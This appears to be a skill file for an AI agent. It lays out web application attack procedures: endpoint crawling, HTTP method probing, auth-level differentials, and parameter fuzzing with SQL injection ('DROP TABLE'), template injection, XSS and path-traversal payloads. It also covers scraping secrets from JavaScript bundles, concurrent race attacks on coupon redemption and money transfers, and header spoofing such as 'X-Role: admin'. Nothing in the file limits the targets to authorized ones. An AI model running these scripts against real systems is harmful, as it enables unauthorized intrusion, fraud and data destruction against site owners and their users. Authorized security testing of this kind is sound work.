---
name: vuln-research
description: "Invoke this skill to find logic vulnerabilities without relying on template scanners. Uses behavioral analysis of API responses, differential testing, parameter fuzzing, and source code analysis to discover 0-day-class application-specific flaws."
---

# vuln-research: logic-based vulnerability discovery

## Philosophy

Templates find known bugs. This skill finds **unknown bugs** by:
1. Observing how the app behaves across states
2. Testing boundary conditions the developer didn't anticipate
3. Finding discrepancies between intended and actual behavior
4. Mapping trust boundaries and testing each one

## A. API behavioral analysis

```bash
TARGET="https://api.target.com"

# 1. Map all endpoints (even undocumented)
# Crawl + JS extraction
katana -u "$TARGET" -d 5 -jc -kf -silent 2>/dev/null | \
  grep -oE 'https?://[^"'"'"' ]+' | sort -u | tee /workspace/research/endpoints.txt

# Extract API paths from JS bundles
curl -sL "$TARGET" | grep -oE 'src="([^"]+\.js)"' | awk -F'"' '{print $2}' | while read js; do
  curl -sL "${TARGET}${js}" | grep -oE '"/api/[a-zA-Z0-9/_-]+"' | tr -d '"'
done | sort -u >> /workspace/research/endpoints.txt

# 2. Test each endpoint with different HTTP methods
while read url; do
  for method in GET POST PUT DELETE PATCH OPTIONS HEAD; do
    code=$(curl -s -X "$method" "$url" -w "%{http_code}" -o /dev/null -H "Content-Type: application/json" 2>/dev/null)
    [[ "$code" != "404" && "$code" != "405" ]] && echo "$method $url → $code"
  done
done < /workspace/research/endpoints.txt | tee /workspace/research/method-matrix.txt
```

## B. Differential testing (find inconsistencies)

```python
import requests, json, time, hashlib

session = requests.Session()
BASE = "https://TARGET"

def normalize(r):
    """Extract comparable fingerprint from response"""
    return {
        "status": r.status_code,
        "size": len(r.content),
        "hash": hashlib.md5(r.content).hexdigest()[:8],
        "headers": dict(r.headers),
    }

# 1. Auth state differential: same endpoint, different auth levels
endpoints = ["/api/users", "/api/admin", "/api/config", "/api/debug"]
auth_levels = {
    "none":   {},
    "user":   {"Authorization": "Bearer USER_TOKEN"},
    "admin":  {"Authorization": "Bearer ADMIN_TOKEN"},
    "wrong":  {"Authorization": "Bearer INVALID_TOKEN"},
}

for ep in endpoints:
    results = {}
    for level, headers in auth_levels.items():
        r = session.get(f"{BASE}{ep}", headers=headers)
        results[level] = normalize(r)
    
    # Find interesting discrepancies
    statuses = set(v['status'] for v in results.values())
    if len(statuses) > 2:  # more than expected (200/401 = normal)
        print(f"[!] {ep} has {len(statuses)} different responses: {results}")

# 2. Time-based analysis (detect hidden processing)
for ep in endpoints:
    times = []
    for _ in range(3):
        t0 = time.time()
        session.get(f"{BASE}{ep}")
        times.append(time.time() - t0)
    avg = sum(times) / len(times)
    if avg > 2.0:
        print(f"[!] {ep} slow ({avg:.1f}s) — possible injection point")
```

## C. Parameter boundary testing

```python
import requests, itertools

session = requests.Session()
BASE = "https://TARGET"

# 1. Integer boundaries
int_boundaries = [
    0, 1, -1,
    2**7, 2**7-1, 2**7+1,    # int8 boundary
    2**15, 2**15-1,            # int16
    2**31, 2**31-1, -2**31,   # int32
    2**32, 2**32-1,            # uint32
    2**63, 2**63-1,            # int64
    9999999999999,             # large decimal
    0.001, 0.0001,             # tiny float
    float('inf'),              # infinity (JSON: Infinity or null)
]

ENDPOINT = "/api/order"
PARAM = "quantity"
for val in int_boundaries:
    try:
        r = session.post(f"{BASE}{ENDPOINT}", json={PARAM: val, "product_id": 1})
        if r.status_code not in [400, 422]:
            print(f"[!] {PARAM}={val} → {r.status_code}: {r.text[:80]}")
    except: pass

# 2. String boundary testing
str_boundaries = [
    "",                          # empty
    " ",                         # whitespace
    "null", "undefined", "None", # null-like strings
    "true", "false", "True",     # bool-like
    "0", "1", "-1",              # numeric strings
    "a" * 1000,                  # very long
    "a" * 65536,                 # max string
    "\x00",                      # null byte
    "\n\r",                      # CRLF
    "';DROP TABLE users;--",     # SQLi
    "{{7*7}}",                   # SSTI
    "<script>alert(1)</script>", # XSS
    "../../../etc/passwd",       # path traversal
    "javascript:alert(1)",       # proto injection
]

for val in str_boundaries:
    try:
        r = session.post(f"{BASE}/api/search", json={"q": val}, timeout=5)
        if r.status_code == 200 and len(r.content) > 100:
            print(f"q={repr(val[:20])} → {r.status_code} ({len(r.content)}b): {r.text[:60]}")
    except requests.exceptions.Timeout:
        print(f"[!] TIMEOUT on q={repr(val[:20])} — possible injection")
```

## D. Source code / client-side analysis

```bash
TARGET="https://TARGET"

# 1. Download and analyze all JS bundles
mkdir -p /workspace/research/js/
curl -s "$TARGET" | grep -oE 'src="([^"]+\.js)"' | awk -F'"' '{print $2}' | while read js_path; do
  full_url="${TARGET}${js_path}"
  fname=$(basename "$js_path")
  curl -sL "$full_url" -o "/workspace/research/js/$fname"
  echo "[*] Downloaded: $fname"
done

# 2. Analyze for security-relevant patterns
find /workspace/research/js/ -name "*.js" | while read f; do
  echo "=== $f ==="
  
  # Hardcoded secrets
  grep -oE '(api[_-]?key|password|secret|token)\s*[=:]\s*["'"'"'][^"'"'"']{6,}["'"'"']' "$f" | head -5
  
  # Internal URLs / endpoints
  grep -oE 'https?://[a-zA-Z0-9._/-]+' "$f" | grep -v "cdn\|static\|fonts\|google\|aws.com" | head -10
  
  # Admin / debug paths
  grep -oE '"/[a-z_-]*(admin|debug|internal|private|secret|mgmt)[a-z_/-]*"' "$f" | head -10
  
  # Crypto weak patterns
  grep -oiE '(md5|sha1|des|rc4|base64)\(' "$f" | head -5
  
  # Prototype pollution
  grep -E '__proto__|constructor\[.prototype.\]|Object\.assign' "$f" | head -5
done

# 3. Beautify minified JS for manual review
node -e "
const fs = require('fs');
const f = '/workspace/research/js/index.js';
const content = fs.readFileSync(f, 'utf8');
// Extract strings, function names
const strings = content.match(/['\`\"][^'\`\"]{20,100}['\`\"]/g) || [];
strings.forEach(s => console.log(s));
" 2>/dev/null | sort -u | head -100
```

## E. Race condition hunter

```python
import requests, asyncio, aiohttp, time

async def race_test(url, payload, n_concurrent=20):
    """Send N identical requests simultaneously"""
    async with aiohttp.ClientSession() as session:
        tasks = [
            session.post(url, json=payload, ssl=False)
            for _ in range(n_concurrent)
        ]
        t0 = time.time()
        responses = await asyncio.gather(*tasks, return_exceptions=True)
        elapsed = time.time() - t0
    
    results = {}
    for r in responses:
        if isinstance(r, Exception):
            results['error'] = results.get('error', 0) + 1
        else:
            status = r.status
            results[status] = results.get(status, 0) + 1
    
    print(f"Race test ({n_concurrent} concurrent, {elapsed:.2f}s):")
    for status, count in sorted(results.items()):
        print(f"  HTTP {status}: {count}x")
    
    # Interesting: if most return 200 but we expected only 1 success
    if results.get(200, 0) > 1:
        print(f"[!!!] RACE CONDITION: {results.get(200)} successful responses (expected 1)")
    return results

# Test: redeem discount code concurrently
# asyncio.run(race_test("https://TARGET/api/redeem", {"code": "ONCE_ONLY", "user_id": "attacker"}))

# Test: transfer money simultaneously
# asyncio.run(race_test("https://TARGET/api/transfer", {"amount": 100, "to": "attacker"}))
```

## F. Trust boundary mapping

```
Map every place where:
- User-controlled input enters server-side logic
- Client-side validation is the only check
- Server trusts a value from HTTP header (X-Forwarded-For, X-User-ID, X-Role)
- Object IDs are predictable (sequential, UUID v1, timestamp-based)
- State is stored client-side (cookie, localStorage) without server validation

For each boundary:
1. Can the user submit values outside the expected range?
2. Does the server validate again after client validation?
3. Can concurrent requests bypass single-use checks?
4. Can you jump states in a multi-step workflow?
```

```bash
# Check if server trusts X-Forwarded-For for IP-based logic
curl -s -H "X-Forwarded-For: 127.0.0.1" "https://TARGET/api/admin" -w "%{http_code}"
curl -s -H "X-Forwarded-For: 10.0.0.1" "https://TARGET/internal" -w "%{http_code}"

# Check if server trusts X-User-ID header
curl -s -H "X-User-ID: 1" "https://TARGET/api/profile" -w "%{http_code}"
curl -s -H "X-Role: admin" "https://TARGET/api/admin/users" -w "%{http_code}"

# Check if referer-based logic (some apps restrict features by Referer)
curl -s -H "Referer: https://TARGET/vip-page" "https://TARGET/api/vip-action" -w "%{http_code}"
```

## Save findings

```bash
mkdir -p /workspace/research/
# Document each anomaly found:
# endpoint | method | parameter | value_tested | expected | actual | severity_estimate
```
